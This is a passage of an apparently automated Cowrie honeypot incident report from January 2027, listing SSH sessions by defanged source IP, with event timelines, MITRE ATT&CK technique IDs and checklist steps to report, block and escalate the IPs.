| **First Seen** | 2027-01-01 03:58 |
| **Last Seen** | 2027-01-01 03:58 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 03:58:31` | `cowrie.session.connect` |
| `2027-01-01 03:58:31` | `cowrie.client.version` |
| `2027-01-01 03:58:31` | `cowrie.client.kex` |
| `2027-01-01 03:58:32` | `cowrie.login.success` |
| `2027-01-01 03:58:32` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `89.163.214[.]110` to AbuseIPDB if not already reported
- [ ] Block `89.163.214[.]110` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-11ec6562dad0

| Field | Detail |
|---|---|
| **Source IP** | `129.146.58[.]81` |
| **First Seen** | 2027-01-01 04:01 |
| **Last Seen** | 2027-01-01 04:01 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 04:01:42` | `cowrie.session.connect` |
| `2027-01-01 04:01:42` | `cowrie.client.version` |
| `2027-01-01 04:01:42` | `cowrie.client.kex` |
| `2027-01-01 04:01:43` | `cowrie.login.success` |
| `2027-01-01 04:01:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `129.146.58[.]81` to AbuseIPDB if not already reported
- [ ] Block `129.146.58[.]81` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-62470b641442

| Field | Detail |
|---|---|
| **Source IP** | `27.110.166[.]67` |
| **First Seen** | 2027-01-01 04:01 |
| **Last Seen** | 2027-01-01 04:01 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 04:01:56` | `cowrie.session.connect` |
| `2027-01-01 04:01:56` | `cowrie.client.version` |
| `2027-01-01 04:01:56` | `cowrie.client.kex` |
| `2027-01-01 04:01:57` | `cowrie.login.success` |
| `2027-01-01 04:01:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `27.110.166[.]67` to AbuseIPDB if not already reported
- [ ] Block `27.110.166[.]67` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a3bca996f5ae

| Field | Detail |
|---|---|
| **Source IP** | `4.157.250[.]195` |
| **First Seen** | 2027-01-01 04:02 |
| **Last Seen** | 2027-01-01 04:02 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 04:02:39` | `cowrie.session.connect` |
| `2027-01-01 04:02:39` | `cowrie.client.version` |
| `2027-01-01 04:02:39` | `cowrie.client.kex` |
| `2027-01-01 04:02:40` | `cowrie.login.success` |
| `2027-01-01 04:02:40` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `4.157.250[.]195` to AbuseIPDB if not already reported
- [ ] Block `4.157.250[.]195` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e45a31046dac

| Field | Detail |
|---|---|
| **Source IP** | `106.12.51[.]76` |
| **First Seen** | 2027-01-01 04:02 |
| **Last Seen** | 2027-01-01 04:07 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 04:02:41` | `cowrie.session.connect` |
| `2027-01-01 04:02:41` | `cowrie.client.version` |
| `2027-01-01 04:02:41` | `cowrie.client.kex` |
| `2027-01-01 04:02:43` | `cowrie.login.success` |
| `2027-01-01 04:07:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `106.12.51[.]76` to AbuseIPDB if not already reported
- [ ] Block `106.12.51[.]76` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1fd57a5903d8

| Field | Detail |
|---|---|
| **Source IP** | `45.79.115[.]59` |
| **First Seen** | 2027-01-01 04:03 |
| **Last Seen** | 2027-01-01 04:03 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: */*, Accept-Encoding: gzip, User-Agent: Mozilla/5.0 zgrab/0.x` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2027-01-01 04:03:04` | `cowrie.session.connect` |
| `2027-01-01 04:03:04` | `cowrie.login.success` |
| `2027-01-01 04:03:05` | `cowrie.session.params` |
| `2027-01-01 04:03:05` | `cowrie.command.input` |
| `2027-01-01 04:03:05` | `cowrie.command.failed` |
| `2027-01-01 04:03:05` | `cowrie.command.input` |
| `2027-01-01 04:03:05` | `cowrie.command.failed` |
| `2027-01-01 04:03:05` | `cowrie.command.input` |
| `2027-01-01 04:03:05` | `cowrie.command.failed` |
| `2027-01-01 04:03:05` | `cowrie.command.input` |
| `2027-01-01 04:03:05` | `cowrie.log.closed` |
| `2027-01-01 04:03:05` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.79.115[.]59` to AbuseIPDB if not already reported
- [ ] Block `45.79.115[.]59` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (328) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-d5d5e573d096 | HIGH | `200.105.141[.]172` | 2027-01-01 04:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b192ed70d9ee | HIGH | `159.203.246[.]211` | 2027-01-01 04:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-22fa26d2156d | HIGH | `45.79.181[.]251` | 2027-01-01 04:10 | Y | 3 | 0 | `T1078` |
| IR-ee173cf88256 | HIGH | `211.106.133[.]202` | 2027-01-01 04:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2bdcf5b51cf4 | HIGH | `47.252.50[.]80` | 2027-01-01 04:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1928da0cf310 | HIGH | `47.251.114[.]200` | 2027-01-01 04:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-058f4c867ea7 | HIGH | `62.171.159[.]235` | 2027-01-01 04:38 | Y | 0 | 0 | `T1078 · T1592` |
| IR-071a770f98b1 | HIGH | `80.94.92[.]179` | 2027-01-01 04:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bd06a16e14e8 | HIGH | `80.94.92[.]179` | 2027-01-01 04:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-167796c41da8 | HIGH | `65.49.1[.]10` | 2027-01-01 04:50 | Y | 3 | 0 | `T1078` |
| IR-1486dc16cff0 | HIGH | `47.84.178[.]175` | 2027-01-01 04:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b64f235a2eeb | HIGH | `57.128.190[.]44` | 2027-01-01 04:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ca82da9ced29 | HIGH | `163.7.8[.]79` | 2027-01-01 04:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-654ce362c6f7 | HIGH | `129.121.139[.]180` | 2027-01-01 04:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c3430de68e76 | HIGH | `118.145.238[.]60` | 2027-01-01 04:59 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5da665473426 | HIGH | `80.94.92[.]179` | 2027-01-01 05:02 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-60976365b381 | HIGH | `80.94.92[.]179` | 2027-01-01 05:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d80a2a0ebd66 | HIGH | `47.236.29[.]233` | 2027-01-01 05:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a58f9ae5f2be | HIGH | `80.94.92[.]179` | 2027-01-01 05:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cf84503d6ab0 | HIGH | `80.94.92[.]179` | 2027-01-01 05:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f6f4fcedb6d9 | HIGH | `47.237.115[.]131` | 2027-01-01 05:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fc11c9da60a4 | HIGH | `80.94.92[.]179` | 2027-01-01 05:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f94855208b11 | HIGH | `80.94.92[.]179` | 2027-01-01 05:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-541af914dc42 | HIGH | `138.226.239[.]233` | 2027-01-01 05:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6a31aafc614c | HIGH | `8.222.165[.]93` | 2027-01-01 05:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c505afef5cc2 | HIGH | `43.139.108[.]227` | 2027-01-01 05:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e0d985ba6f4c | HIGH | `80.94.92[.]179` | 2027-01-01 05:33 | Y | 0 | 0 | `T1078 · T1592` |
| IR-56901f2b688f | HIGH | `202.150.138[.]154` | 2027-01-01 05:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7604303bf136 | HIGH | `119.91.70[.]165` | 2027-01-01 05:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5ae1034e954e | HIGH | `198.74.56[.]135` | 2027-01-01 05:47 | Y | 3 | 0 | `T1078` |
| IR-9bbab3023a88 | HIGH | `182.92.202[.]229` | 2027-01-01 05:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7c063b681f05 | HIGH | `67.52.95[.]38` | 2027-01-01 05:53 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-f8782e65641a | HIGH | `67.52.95[.]38` | 2027-01-01 05:53 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3af7dd03cdc6 | HIGH | `180.94.75[.]246` | 2027-01-01 05:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fe21e9487d59 | HIGH | `179.32.207[.]128` | 2027-01-01 05:59 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0c351ba53176 | HIGH | `47.243.170[.]202` | 2027-01-01 06:00 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f50f50f61d61 | HIGH | `180.184.178[.]165` | 2027-01-01 06:00 | Y | 24 | 0 | `T1078 · T1083 · T1592` |
| IR-1e461f2d4a43 | HIGH | `8.222.139[.]193` | 2027-01-01 06:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-42cad7115c9f | HIGH | `47.237.71[.]57` | 2027-01-01 06:05 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3c59fb4739c0 | HIGH | `43.143.113[.]228` | 2027-01-01 06:05 | Y | 0 | 0 | `T1078 · T1592` |
| IR-035b0d783ce6 | HIGH | `195.122.253[.]45` | 2027-01-01 06:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0f93ccb8ba85 | HIGH | `213.202.208[.]111` | 2027-01-01 06:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a20a2f48522d | HIGH | `8.222.157[.]9` | 2027-01-01 06:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c03b6fda435f | HIGH | `202.218.225[.]131` | 2027-01-01 06:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9ca971c34380 | HIGH | `58.69.56[.]44` | 2027-01-01 06:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e4e2e7d11dd2 | HIGH | `62.83.123[.]96` | 2027-01-01 06:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-958cea02ea39 | HIGH | `134.122.103[.]162` | 2027-01-01 06:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a84e427ae093 | HIGH | `77.239.124[.]150` | 2027-01-01 06:42 | Y | 1 | 0 | `T1078 · T1592` |
| IR-68251ee70be8 | HIGH | `45.79.207[.]181` | 2027-01-01 06:42 | Y | 3 | 0 | `T1078` |
| IR-afc87343be4c | HIGH | `121.196.164[.]247` | 2027-01-01 06:56 | Y | 0 | 0 | `T1078 · T1592` |
| IR-caecdf7c8b62 | HIGH | `43.131.232[.]98` | 2027-01-01 06:56 | Y | 0 | 0 | `T1078 · T1592` |
| IR-671edef45262 | HIGH | `200.105.141[.]172` | 2027-01-01 06:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e6da9fe76b01 | HIGH | `20.24.137[.]18` | 2027-01-01 06:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5915b51f5233 | HIGH | `66.116.225[.]71` | 2027-01-01 07:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7cc907c41959 | HIGH | `170.239.97[.]165` | 2027-01-01 07:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-eb4e55408fa6 | HIGH | `47.245.102[.]90` | 2027-01-01 07:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8cbef2904155 | HIGH | `157.230.242[.]116` | 2027-01-01 07:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f2bb941a99b6 | HIGH | `172.236.228[.]197` | 2027-01-01 07:19 | Y | 3 | 0 | `T1078` |
| IR-ab938758fd56 | HIGH | `42.193.126[.]9` | 2027-01-01 07:27 | Y | 0 | 0 | `T1078 · T1592` |
| IR-55a9f622aea2 | HIGH | `138.226.239[.]233` | 2027-01-01 07:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d59feaf79692 | HIGH | `8.222.250[.]29` | 2027-01-01 07:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-55176e2ef2e1 | HIGH | `192.155.90[.]220` | 2027-01-01 07:54 | Y | 3 | 0 | `T1078` |
| IR-f61ff55e92c1 | HIGH | `77.239.124[.]150` | 2027-01-01 08:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-dc3cae04962f | HIGH | `125.124.41[.]140` | 2027-01-01 08:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-2231387bc71c | HIGH | `129.121.142[.]157` | 2027-01-01 08:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bf36416eacc7 | HIGH | `77.239.124[.]53` | 2027-01-01 08:09 | Y | 0 | 0 | `T1078` |
| IR-37241b2dd0cc | HIGH | `152.32.149[.]19` | 2027-01-01 08:11 | Y | 2 | 0 | `T1078` |
| IR-064c57b48a5c | HIGH | `129.121.145[.]108` | 2027-01-01 08:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f17ccc22f024 | HIGH | `152.32.149[.]19` | 2027-01-01 08:12 | Y | 0 | 0 | `T1078` |
| IR-ded828169c33 | HIGH | `8.215.16[.]177` | 2027-01-01 08:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e68a859bd069 | HIGH | `87.192.231[.]84` | 2027-01-01 08:15 | Y | 9 | 0 | `T1057 · T1078 · T1083` |
| IR-4afcf46d4389 | HIGH | `91.126.95[.]174` | 2027-01-01 08:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a1a162d6253e | HIGH | `47.237.166[.]31` | 2027-01-01 08:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ce4bac0df9ca | HIGH | `47.236.24[.]128` | 2027-01-01 08:23 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8f4ccb2d7747 | HIGH | `47.82.116[.]231` | 2027-01-01 08:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-eca0b7dfd46b | HIGH | `85.95.166[.]40` | 2027-01-01 08:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3767b6231d7c | HIGH | `47.83.22[.]178` | 2027-01-01 08:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-79cf97f37e02 | HIGH | `8.155.138[.]169` | 2027-01-01 08:41 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c32dc18bf016 | HIGH | `85.216.81[.]75` | 2027-01-01 08:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f423683a9036 | HIGH | `81.211.72[.]167` | 2027-01-01 08:48 | Y | 0 | 0 | `T1078 · T1592` |
| IR-caac218f1a3c | HIGH | `202.189.23[.]9` | 2027-01-01 08:49 | Y | 1 | 0 | `T1078` |
| IR-5cae52344dcb | HIGH | `47.236.101[.]80` | 2027-01-01 08:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-60dfa1b65d54 | HIGH | `47.237.176[.]229` | 2027-01-01 08:56 | Y | 0 | 0 | `T1078 · T1592` |
| IR-eb72422f5205 | HIGH | `45.194.92[.]22` | 2027-01-01 08:58 | Y | 0 | 0 | `T1078 · T1592` |
| IR-91bdf9fe0e94 | HIGH | `47.118.57[.]196` | 2027-01-01 09:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-c9173602f72f | HIGH | `120.55.242[.]57` | 2027-01-01 09:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2d88188f9cc6 | HIGH | `45.170.83[.]146` | 2027-01-01 09:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3b26b628ca94 | HIGH | `182.237.13[.]208` | 2027-01-01 09:24 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-a52e5520318a | HIGH | `182.237.13[.]208` | 2027-01-01 09:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bba4da218fa7 | HIGH | `152.32.211[.]199` | 2027-01-01 09:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4f690aa93d90 | HIGH | `35.210.125[.]90` | 2027-01-01 09:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cd1190121976 | HIGH | `207.154.244[.]110` | 2027-01-01 09:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-23ede3d407e2 | HIGH | `120.25.199[.]213` | 2027-01-01 09:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-70b64a02bdda | HIGH | `36.64.190[.]82` | 2027-01-01 09:45 | Y | 0 | 0 | `T1078 · T1592` |
| IR-72391fc03690 | HIGH | `47.236.138[.]169` | 2027-01-01 09:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4488f266d5a0 | HIGH | `200.105.141[.]172` | 2027-01-01 09:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e1533613323e | HIGH | `152.32.254[.]89` | 2027-01-01 09:57 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3dc099044cfc | HIGH | `92.118.39[.]10` | 2027-01-01 09:59 | Y | 0 | 0 | `T1078` |
| IR-6248653b4a04 | HIGH | `193.148.56[.]2` | 2027-01-01 10:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-e56e515ffc9a | HIGH | `202.189.23[.]9` | 2027-01-01 10:03 | Y | 0 | 0 | `T1078` |
_… 228 more priority case(s) in ir_cases.json_

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `31.220.0[.]26` | **4** | 2027-01-01 05:59 | 2027-01-01 10:26 | 2m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **3** | 2027-01-01 06:40 | 2027-01-01 10:15 | 3m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]17` | **3** | 2027-01-01 07:16 | 2027-01-01 11:05 | 0m | 0 | `T1592` | 🟢 LOW |
| `1.54.217[.]117` | **2** | 2027-01-01 15:53 | 2027-01-01 16:10 | 4m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2027-01-01 12:47 | 2027-01-01 14:32 | 1m | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | **2** | 2027-01-01 17:42 | 2027-01-01 18:20 | 2m | 0 | `T1592` | 🟢 LOW |
| `36.134.203[.]156` | **2** | 2027-01-01 13:55 | 2027-01-01 14:12 | 4m | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | **2** | 2027-01-01 14:41 | 2027-01-01 16:26 | 0m | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]150` | **2** | 2027-01-01 06:42 | 2027-01-01 08:08 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `102.164.29[.]247` | 1 | 2027-01-01 17:17 | 2027-01-01 17:18 | 11s | 0 | `T1592` | 🟢 LOW |
| `103.14.33[.]174` | 1 | 2027-01-01 11:00 | 2027-01-01 11:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.203.57[.]19` | 1 | 2027-01-01 08:20 | 2027-01-01 08:20 | 5s | 0 | `T1592` | 🟢 LOW |
| `103.49.188[.]186` | 1 | 2027-01-01 06:17 | 2027-01-01 06:19 | 120s | 0 | `T1592` | 🟢 LOW |
| `106.12.179[.]53` | 1 | 2027-01-01 07:42 | 2027-01-01 07:42 | 5s | 0 | `T1592` | 🟢 LOW |
| `111.228.14[.]97` | 1 | 2027-01-01 08:00 | 2027-01-01 08:00 | 8s | 0 | `T1592` | 🟢 LOW |
| `112.186.234[.]244` | 1 | 2027-01-01 12:31 | 2027-01-01 12:31 | 20s | 0 | `T1592` | 🟢 LOW |
| `118.194.228[.]167` | 1 | 2027-01-01 17:36 | 2027-01-01 17:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `119.166.157[.]141` | 1 | 2027-01-01 16:15 | 2027-01-01 16:17 | 120s | 0 | `T1592` | 🟢 LOW |
| `119.193.154[.]205` | 1 | 2027-01-01 15:38 | 2027-01-01 15:38 | 15s | 0 | `T1592` | 🟢 LOW |
| `121.142.204[.]4` | 1 | 2027-01-01 18:42 | 2027-01-01 18:42 | 18s | 0 | `T1592` | 🟢 LOW |
| `121.175.168[.]8` | 1 | 2027-01-01 11:29 | 2027-01-01 11:29 | 24s | 0 | `T1592` | 🟢 LOW |
| `122.100.129[.]203` | 1 | 2027-01-01 08:33 | 2027-01-01 08:33 | 19s | 0 | `T1592` | 🟢 LOW |
| `125.124.41[.]140` | 1 | 2027-01-01 08:00 | 2027-01-01 08:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `125.39.157[.]157` | 1 | 2027-01-01 09:11 | 2027-01-01 09:13 | 120s | 0 | `T1592` | 🟢 LOW |
| `14.103.119[.]118` | 1 | 2027-01-01 10:17 | 2027-01-01 10:19 | 120s | 0 | `T1592` | 🟢 LOW |
| `14.50.1[.]151` | 1 | 2027-01-01 04:30 | 2027-01-01 04:30 | 17s | 0 | `T1592` | 🟢 LOW |
| `14.50.1[.]151` | 1 | 2027-01-01 15:35 | 2027-01-01 15:36 | 22s | 0 | `T1592` | 🟢 LOW |
| `14.57.186[.]60` | 1 | 2027-01-01 10:50 | 2027-01-01 10:50 | 23s | 0 | `T1592` | 🟢 LOW |
| `148.153.188[.]246` | 1 | 2027-01-01 16:31 | 2027-01-01 16:31 | 15s | 0 | `T1592` | 🟢 LOW |
| `152.32.149[.]19` | 1 | 2027-01-01 08:11 | 2027-01-01 08:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `170.150.156[.]57` | 1 | 2027-01-01 13:11 | 2027-01-01 13:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `170.150.92[.]141` | 1 | 2027-01-01 10:55 | 2027-01-01 10:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.105.128[.]12` | 1 | 2027-01-01 07:09 | 2027-01-01 07:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]197` | 1 | 2027-01-01 07:19 | 2027-01-01 07:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]198` | 1 | 2027-01-01 03:28 | 2027-01-01 03:28 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]198` | 1 | 2027-01-01 07:43 | 2027-01-01 07:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `172.56.108[.]156` | 1 | 2027-01-01 12:39 | 2027-01-01 12:40 | 47s | 0 | `T1592` | 🟢 LOW |
| `173.255.212[.]137` | 1 | 2027-01-01 07:58 | 2027-01-01 07:58 | 4s | 0 | `T1592` | 🟢 LOW |
| `173.255.221[.]189` | 1 | 2027-01-01 09:38 | 2027-01-01 09:38 | 1s | 0 | `T1592` | 🟢 LOW |
| `173.255.221[.]189` | 1 | 2027-01-01 14:41 | 2027-01-01 14:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `175.212.14[.]40` | 1 | 2027-01-01 15:15 | 2027-01-01 15:15 | 30s | 0 | `T1592` | 🟢 LOW |
| `176.202.110[.]31` | 1 | 2027-01-01 09:00 | 2027-01-01 09:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `182.165.183[.]50` | 1 | 2027-01-01 03:54 | 2027-01-01 03:54 | 12s | 0 | `T1592` | 🟢 LOW |
| `183.105.117[.]16` | 1 | 2027-01-01 17:57 | 2027-01-01 17:57 | 26s | 0 | `T1592` | 🟢 LOW |
| `185.42.40[.]15` | 1 | 2027-01-01 04:36 | 2027-01-01 04:36 | 0s | 0 | `T1592` | 🟢 LOW |
| `188.130.180[.]9` | 1 | 2027-01-01 03:33 | 2027-01-01 03:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `192.155.90[.]220` | 1 | 2027-01-01 07:54 | 2027-01-01 07:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `192.248.150[.]180` | 1 | 2027-01-01 08:38 | 2027-01-01 08:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.32.249[.]163` | 1 | 2027-01-01 03:58 | 2027-01-01 03:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]152` | 1 | 2027-01-01 16:33 | 2027-01-01 16:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `198.74.56[.]46` | 1 | 2027-01-01 14:41 | 2027-01-01 14:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `199.165.159[.]137` | 1 | 2027-01-01 06:49 | 2027-01-01 06:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.168.122[.]61` | 1 | 2027-01-01 13:49 | 2027-01-01 13:49 | 9s | 0 | `T1592` | 🟢 LOW |
| `20.65.179[.]162` | 1 | 2027-01-01 18:00 | 2027-01-01 18:00 | 10s | 0 | `T1592` | 🟢 LOW |
| `210.87.84[.]35` | 1 | 2027-01-01 18:54 | 2027-01-01 18:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `213.174.21[.]26` | 1 | 2027-01-01 08:17 | 2027-01-01 08:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `213.177.179[.]80` | 1 | 2027-01-01 09:09 | 2027-01-01 09:10 | 10s | 0 | `T1592` | 🟢 LOW |
| `218.152.243[.]192` | 1 | 2027-01-01 11:30 | 2027-01-01 11:31 | 29s | 0 | `T1592` | 🟢 LOW |
| `221.156.173[.]44` | 1 | 2027-01-01 16:06 | 2027-01-01 16:07 | 16s | 0 | `T1592` | 🟢 LOW |
| `24.191.106[.]55` | 1 | 2027-01-01 17:30 | 2027-01-01 17:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.129.187[.]38` | 1 | 2027-01-01 17:51 | 2027-01-01 17:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `31.128.168[.]124` | 1 | 2027-01-01 03:48 | 2027-01-01 03:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.206.155[.]5` | 1 | 2027-01-01 03:29 | 2027-01-01 03:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.125[.]90` | 1 | 2027-01-01 09:34 | 2027-01-01 09:34 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.205[.]173` | 1 | 2027-01-01 03:15 | 2027-01-01 03:15 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.225[.]233` | 1 | 2027-01-01 09:34 | 2027-01-01 09:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.231[.]84` | 1 | 2027-01-01 03:53 | 2027-01-01 03:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `35.210.47[.]104` | 1 | 2027-01-01 03:02 | 2027-01-01 03:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `37.55.91[.]169` | 1 | 2027-01-01 16:29 | 2027-01-01 16:29 | 0s | 0 | `T1592` | 🟢 LOW |
| `38.17.171[.]104` | 1 | 2027-01-01 04:40 | 2027-01-01 04:41 | 12s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2027-01-01 06:51 | 2027-01-01 06:51 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2027-01-01 11:57 | 2027-01-01 11:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.109[.]17` | 1 | 2027-01-01 04:00 | 2027-01-01 04:00 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.109[.]17` | 1 | 2027-01-01 08:53 | 2027-01-01 08:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.12[.]214` | 1 | 2027-01-01 04:55 | 2027-01-01 04:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.33.12[.]214` | 1 | 2027-01-01 07:43 | 2027-01-01 07:43 | 0s | 0 | `T1592` | 🟢 LOW |
